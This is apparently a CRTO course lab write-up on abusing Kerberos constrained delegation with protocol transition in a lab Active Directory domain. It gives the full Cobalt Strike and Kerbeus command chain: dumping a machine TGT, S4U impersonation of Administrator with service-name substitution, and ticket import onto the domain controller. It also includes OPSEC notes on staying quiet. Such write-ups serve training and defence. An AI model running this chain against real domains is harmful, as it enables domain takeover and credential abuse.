---
title: "Kerberos Delegation - CRTO Lab Write-up"
date: 2026-12-06
category: "CRTO"
nav_title: "Kerberos Challenge"
nav_order: 2
tags: [CRTO, Kerberos, Constrained Delegation, Active Directory]
excerpt: "Identifying and exploiting a constrained-delegation misconfiguration with protocol transition to move laterally onto a domain controller, completed as part of Zero-Point Security's Red Team Ops (CRTO) course."
status: published
---

Identifying and exploiting a **constrained-delegation** misconfiguration with **protocol transition** to move laterally onto a domain controller, completed as part of Zero-Point Security's **Red Team Ops (CRTO)** course.

<figure><img src="../assets/img/crto-kerberos-delegation/1.png" alt="Kerberos Challenge brief beside Cobalt Strike showing two Beacons on LON-WKSTN-1, pchilds and SYSTEM" loading="lazy"><figcaption>Figure 1. The challenge brief and the starting position - two Beacons on LON-WKSTN-1, one as the pchilds domain user and one as SYSTEM.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/1.1.png" alt="Beacon ls of the lon-dc-1 c$ share returning ERROR_ACCESS_DENIED" loading="lazy"><figcaption>Figure 2. Starting constraint - listing the c$ share on lon-dc-1 returns ERROR_ACCESS_DENIED, so there is no DC access yet.</figcaption></figure>

<details class="section-dropdown" id="overview">
<summary><span>Overview</span><span class="dropdown-icon">+</span></summary>
<div class="section-dropdown-content">
<p><strong>Objective:</strong> identify a Kerberos (mis)configuration in the Contoso domain and exploit it to move laterally onto the domain controller, <code>lon-dc-1</code>.</p>
<p><strong>Starting position:</strong> two beacons on LON-WKSTN-1 - one as the domain user <code>CONTOSO\pchilds</code>, one as SYSTEM.</p>
<p>This challenge is less about running an exploit and more about reading the environment correctly. Active Directory supports several delegation models, each abused differently, and the whole task hinges on recognising which one is present and whether it can be pushed all the way to the DC. The finding, in one line: <code>LON-WKSTN-1$</code> is configured for constrained delegation with protocol transition to <code>ldap/lon-dc-1</code> - and because we already hold SYSTEM on that very host, we <em>are</em> the delegating account, which turns the misconfiguration into a direct path onto the DC.</p>
<p><strong>Delegation primer.</strong> Kerberos delegation lets a service act on a user's behalf when reaching a second service. There are three models, each identified by a different attribute and abused differently:</p>
<table>
<thead><tr><th>Model</th><th>How to spot it</th><th>Abuse</th></tr></thead>
<tbody>
<tr><td>Unconstrained</td><td><code>userAccountControl</code> has TRUSTED_FOR_DELEGATION (0x80000 / 524288)</td><td>Compromise the host, capture any TGT cached there - coerce a DC to authenticate and steal its TGT</td></tr>
<tr><td>Constrained</td><td><code>msDS-AllowedToDelegateTo</code> lists specific SPNs on the account</td><td>S4U2self + S4U2proxy to impersonate a user to those named services</td></tr>
<tr><td>Resource-Based (RBCD)</td><td><code>msDS-AllowedToActOnBehalfOfOtherIdentity</code> set on the target</td><td>Write that attribute on a target you control, then S4U from your account</td></tr>
</tbody>
</table>
<p>The distinction that matters most for this challenge: <code>msDS-AllowedToDelegateTo</code> on an account = constrained delegation outward. If that account <em>also</em> has the TRUSTED_TO_AUTH_FOR_DELEGATION bit (0x1000000 / 16777216) set in its <code>userAccountControl</code>, it has <strong>protocol transition</strong> - the ability to perform S4U2self for any user without needing that user's existing ticket. That single bit is the difference between "delegate a user who already authenticated to me" and "impersonate anyone I like."</p>
</div>
</details>

## Enumeration & diagnosis

All enumeration was done from the SYSTEM beacon over **LDAP only** - no tickets requested, nothing touched.

**Unconstrained delegation:**

```
ldapsearch (&(samAccountType=805306369)(userAccountControl:1.2.840.113556.1.4.803:=524288)) --attributes samAccountName,userAccountControl
```

<figure><img src="../assets/img/crto-kerberos-delegation/2.png" alt="ldapsearch query for unconstrained delegation accounts" loading="lazy"><figcaption>Figure 3. Enumerating unconstrained delegation over LDAP (userAccountControl bit 524288, TRUSTED_FOR_DELEGATION).</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/2.1.png" alt="ldapsearch result showing only LON-DC-1 as unconstrained" loading="lazy"><figcaption>Figure 4. Only LON-DC-1$ is returned (UAC 532480) - expected for a domain controller, so not a usable path.</figcaption></figure>

Returned only `LON-DC-1$` (UAC 532480). A DC is always unconstrained, so this is expected and not a usable finding - the easy "jump to a trusted host and coerce the DC" path is off the table.

**Constrained delegation (computers):**

```
ldapsearch (&(samAccountType=805306369)(msDS-AllowedToDelegateTo=*)) --attributes samAccountName,msDS-AllowedToDelegateTo,userAccountControl
```

<figure><img src="../assets/img/crto-kerberos-delegation/3.png" alt="ldapsearch query for computer accounts with constrained delegation" loading="lazy"><figcaption>Figure 5. Enumerating computer accounts that have msDS-AllowedToDelegateTo set (constrained delegation).</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/3.1.png" alt="ldapsearch result showing LON-WKSTN-1 constrained delegation to ldap/lon-dc-1" loading="lazy"><figcaption>Figure 6. LON-WKSTN-1$ is allowed to delegate to ldap/lon-dc-1, with UAC 16781312 - this is the path.</figcaption></figure>

Returned `LON-WKSTN-1$`, UAC `16781312`, `msDS-AllowedToDelegateTo: ldap/lon-dc-1`. **This is the path.**

**Constrained delegation (users):**

```
ldapsearch (&(samAccountType=805306368)(msDS-AllowedToDelegateTo=*)) --attributes samAccountName,msDS-AllowedToDelegateTo,userAccountControl
```

<figure><img src="../assets/img/crto-kerberos-delegation/4.png" alt="ldapsearch query for user accounts with constrained delegation" loading="lazy"><figcaption>Figure 7. The same query, this time for user accounts with constrained delegation.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/4.1.png" alt="ldapsearch result showing mssql_svc constrained delegation distractor" loading="lazy"><figcaption>Figure 8. mssql_svc delegates to MSSQLSvc/lon-db-2 (UAC 66048) - a distractor pointing at a database server, not the DC.</figcaption></figure>

Returned `mssql_svc` → `MSSQLSvc/lon-db-2` (UAC 66048). This is a **distractor**: it points at a database server rather than the DC, has no protocol-transition bit, and we don't control the account. Ignored.

## Why it's exploitable

Decoding `LON-WKSTN-1$`'s `userAccountControl` of `16781312` is what confirms the whole attack:

- WORKSTATION_TRUST_ACCOUNT (4096)
- TRUSTED_TO_AUTH_FOR_DELEGATION (16777216) - **protocol transition**

```powershell
[Convert]::ToBoolean(16781312 -band 16777216)   # True
```

<figure><img src="../assets/img/crto-kerberos-delegation/5.png" alt="PowerShell band check of userAccountControl returning True" loading="lazy"><figcaption>Figure 9. Confirming protocol transition - UAC 16781312 -band 16777216 (TRUSTED_TO_AUTH_FOR_DELEGATION) returns True.</figcaption></figure>

Three facts then stack into a direct DC compromise:

1. **We already hold the delegating account.** We have SYSTEM on LON-WKSTN-1, which authenticates as the machine account `LON-WKSTN-1$` - the exact account configured for delegation. No credentials to steal, no host to pivot to.
2. **Protocol transition removes the prerequisite.** With TRUSTED_TO_AUTH_FOR_DELEGATION set, S4U2self mints a forwardable ticket for *any* user we name, so S4U2proxy will then succeed impersonating a Domain Admin - we never need that admin to have authenticated anywhere.
3. **The allowed target is the DC's LDAP service.** Delegation to `ldap/lon-dc-1` impersonating an admin is effectively DCSync-level access; and via service-name substitution the final ticket can be swapped to `cifs/lon-dc-1` for direct file access. Either way, we land on the DC.

## Execution

All steps run from the SYSTEM beacon on LON-WKSTN-1, using RalfHacker's Kerbeus BOF.

<figure><img src="../assets/img/crto-kerberos-delegation/6.png" alt="Beacon krb_triage returning unknown command before the BOF is loaded" loading="lazy"><figcaption>Figure 10. Before the BOF is loaded, krb_triage is an unknown command - so it is loaded first.</figcaption></figure>

**1: Load the Kerbeus BOF** (Cobalt Strike → Script Manager → Load):

```
C:\Tools\Kerbeus-BOF\kerbeus_cs.cna
```

<figure><img src="../assets/img/crto-kerberos-delegation/7.png" alt="Cobalt Strike menu with Script Manager highlighted" loading="lazy"><figcaption>Figure 11. Cobalt Strike menu → Script Manager, used to load the Kerbeus BOF.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/7.1.png" alt="Cobalt Strike Script Manager showing the Load button" loading="lazy"><figcaption>Figure 12. The Script Manager with the Load button.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/7.2.png" alt="File picker selecting kerbeus_cs.cna" loading="lazy"><figcaption>Figure 13. Selecting kerbeus_cs.cna from the Kerbeus-BOF tools folder.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/7.3.png" alt="Script Manager listing kerbeus_cs.cna as loaded and ready" loading="lazy"><figcaption>Figure 14. kerbeus_cs.cna loaded and marked ready.</figcaption></figure>

**2: Triage cached tickets** and locate the machine account's SYSTEM logon session (LUID `3e7`):

```
krb_triage
```

<figure><img src="../assets/img/crto-kerberos-delegation/8.png" alt="krb_triage output listing cached Kerberos tickets" loading="lazy"><figcaption>Figure 15. krb_triage lists cached tickets, including the LON-WKSTN-1$ machine-account sessions.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/8.1.png" alt="krb_triage continued showing LUID 3e7 machine account krbtgt tickets" loading="lazy"><figcaption>Figure 16. The SYSTEM logon session (LUID 0x3e7) holds the LON-WKSTN-1$ krbtgt TGT - the ticket to dump.</figcaption></figure>

**3: Dump the machine account's TGT:**

```
krb_dump /luid:3e7 /service:krbtgt
```

<figure><img src="../assets/img/crto-kerberos-delegation/9.png" alt="Beacon running krb_dump for LUID 3e7 krbtgt" loading="lazy"><figcaption>Figure 17. Dumping the machine-account TGT with krb_dump /luid:3e7 /service:krbtgt.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/9.1.png" alt="krb_dump output showing LON-WKSTN-1 machine account under LUID 3e7" loading="lazy"><figcaption>Figure 18. The dump targets LUID 3e7 - UserName LON-WKSTN-1$, UserSID S-1-5-18 (SYSTEM).</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/9.2.png" alt="krb_dump cached ticket zero with base64 TGT" loading="lazy"><figcaption>Figure 19. The extracted forwardable TGT (AES256), base64-encoded, ready for the S4U request.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/9.3.png" alt="krb_dump cached ticket one, forwardable initial TGT" loading="lazy"><figcaption>Figure 20. The initial TGT entry - forwardable and renewable - that is passed to S4U.</figcaption></figure>

**4: S4U with service-name substitution** - impersonate Administrator to the allowed SPN, then swap the service class to `cifs`:

```
krb_s4u /ticket:<LON-WKSTN-1$ TGT> /service:ldap/lon-dc-1 /altservice:cifs /impersonateuser:Administrator
```

<figure><img src="../assets/img/crto-kerberos-delegation/10.png" alt="Beacon krb_s4u command impersonating Administrator with altservice cifs" loading="lazy"><figcaption>Figure 21. krb_s4u impersonating Administrator to ldap/lon-dc-1 with /altservice:cifs.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/10.1.png" alt="krb_s4u output showing S4U2self success" loading="lazy"><figcaption>Figure 22. S4U2self success - a forwardable TGS for Administrator, thanks to protocol transition.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/10.2.png" alt="krb_s4u output showing S4U2proxy success and cifs ticket" loading="lazy"><figcaption>Figure 23. S4U2proxy success - the service name is substituted to cifs/lon-dc-1, giving the usable ticket.</figcaption></figure>

This runs S4U2self (forwardable, thanks to protocol transition) then S4U2proxy. The second ticket it prints - `base64(ticket.kirbi)` for SPN `cifs/lon-dc-1` - is the usable one.

**5: Save the S4U2proxy ticket** to a `.kirbi` file (from your own PowerShell terminal):

```powershell
[IO.File]::WriteAllBytes("C:\Users\Attacker\Desktop\cifs-lon-dc-1.kirbi", [Convert]::FromBase64String("<2nd ticket base64 - the cifs/lon-dc-1 one>"))
```

<figure><img src="../assets/img/crto-kerberos-delegation/11.png" alt="PowerShell WriteAllBytes saving the kirbi ticket, template form" loading="lazy"><figcaption>Figure 24. Writing the S4U2proxy ticket to a .kirbi file (shown with the second-ticket placeholder).</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/11.1.png" alt="PowerShell WriteAllBytes with the real base64 cifs ticket" loading="lazy"><figcaption>Figure 25. The same command with the real base64 ticket for cifs/lon-dc-1.</figcaption></figure>

**6: Import and use the ticket** (in the beacon):

```
rev2self
make_token CONTOSO\Administrator FakePass
kerberos_ticket_use C:\Users\Attacker\Desktop\cifs-lon-dc-1.kirbi
ls \\lon-dc-1\c$
```

<figure><img src="../assets/img/crto-kerberos-delegation/12.png" alt="Beacon rev2self, make_token and kerberos_ticket_use commands" loading="lazy"><figcaption>Figure 26. rev2self, make_token to impersonate the domain Administrator, then kerberos_ticket_use to apply the .kirbi.</figcaption></figure>
<figure><img src="../assets/img/crto-kerberos-delegation/12.1.png" alt="Beacon ls of lon-dc-1 c$ now listing the DC filesystem" loading="lazy"><figcaption>Figure 27. Proof of lateral movement - listing the c$ share on lon-dc-1 now returns the domain controller's filesystem.</figcaption></figure>

`make_token` creates the sacrificial logon session the ticket drops into (the password is irrelevant - Kerberos does the auth). The `ls` returning the DC's filesystem is the proof of lateral movement. (Note: `klist` is not a Cobalt Strike command; use `krb_triage` to inspect loaded tickets, or trust the successful `ls`.)

## Detection & OPSEC

| Point | Detail |
|---|---|
| S4U traffic | S4U2self and S4U2proxy each generate Kerberos 4769 (service-ticket) events on the DC |
| High-value impersonation | A ticket for Administrator to the DC is exactly what ticket-anomaly detection watches for |
| No coercion needed | We already held the delegating account (SYSTEM = machine account), so there's no printer-bug/PetitPotam coercion noise - a notable stealth advantage over the unconstrained path |
| Encryption type | Let Kerbeus use AES where the account supports it; forcing RC4 is an encryption-downgrade indicator |
| Enumeration | The LDAP delegation queries request no tickets and are low-noise |

The quietest element here is that no coercion or credential theft was required - the attack is just legitimate-looking S4U traffic from a host that is genuinely configured to delegate. The loud element is the target: admin-to-DC service tickets deserve scrutiny, so in a real engagement the impersonated principal and the timing would be chosen with care.

## Key takeaways

- **The one-line diagnosis:** `msDS-AllowedToDelegateTo` set **plus** the `userAccountControl` bit 16777216 (TRUSTED_TO_AUTH_FOR_DELEGATION) = constrained delegation with protocol transition, which lets you impersonate anyone.
- **Service-name substitution widens the target.** If the allowed SPN sits on your target host, `/altservice` swaps the service class in the final ticket (`ldap` → `cifs`, `host`, etc.), because the KDC doesn't protect the service name - one allowed SPN effectively grants the whole host.
- **Read the UAC, not just the attribute.** Constrained delegation with protocol transition and without it are very different threats; the difference is a single bit.
- **Watch for distractors.** A second delegation account (`mssql_svc` → a DB server) was present purely to pull attention away from the real path. Enumerate everything, then reason about which finding actually reaches the objective.
- **Enumerate before you act.** The entire exploit flows from three read-only LDAP queries - the misconfiguration is visible long before a single ticket is requested.
